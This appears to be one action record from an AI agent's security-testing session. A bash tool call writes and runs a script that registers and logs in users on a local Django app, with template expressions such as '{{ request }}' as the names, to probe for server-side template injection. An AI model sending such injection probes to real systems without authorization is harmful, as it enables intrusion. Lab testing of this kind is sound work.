# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/regW.sh \u003c\u003c 'SCRIPT'\n#!/bin/bash\nB=http://127.0.0.1:32823\nreg_login(){\n  J=/tmp/w_$1.txt; rm -f $J\n  tok(){ grep -o 'csrfmiddlewaretoken\" value=\"[^\"]*' \"$2\" | cut -d'\"' -f3; }\n  curl -s -c $J $B/accounts/register/step1/ -o /tmp/w1.html; P=$(tok x /tmp/w1.html)\n  curl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$P\" --data-urlencode \"name=$2\" --data-urlencode 'password=SuperSecurePass123' $B/accounts/register/step1/ -o /dev/null\n  curl -s -b $J -c $J $B/accounts/register/step2/ -o /tmp/w2.html; P2=$(tok x /tmp/w2.html)\n  curl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$P2\" --data-urlencode \"email=ww$1@test.local\" $B/accounts/register/step2/ -o /dev/null\n  curl -s -b $J -c $J $B/accounts/register/step3/ -o /tmp/w3.html; P3=$(tok x /tmp/w3.html)\n  curl -s -b $J -c $J -d \"csrfmiddlewaretoken=$P3\" -o /dev/null $B/accounts/register/step3/\n  curl -s -b $J -c $J $B/accounts/login/ -o /tmp/w4.html; PL=$(tok x /tmp/w4.html)\n  L=$(curl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$PL\" --data-urlencode \"username=ww$1@test.local\" --data-urlencode 'password=SuperSecurePass123' -o /dev/null -w '%{http_code}' $B/accounts/login/)\n  if [ \"$L\" = \"302\" ]; then\n    curl -s -b $J -c $J -L $B/accounts/home/ -o /tmp/wh_$1.html\n    echo \"== $1 name=[$2]\"; grep -o 'Welcome, [^\u003c]*' /tmp/wh_$1.html | head -1\n  else\n    echo \"== $1 name=[$2] login failed ($L)\"\n  fi\n}\nreg_login 1 '{{ name }}'\nreg_login 2 '{{ user }}'\nreg_login 3 '{{ request }}'\nexit 0\nSCRIPT\nbash /tmp/regW.sh"},"identifier":"welcome_context_variables"}
```

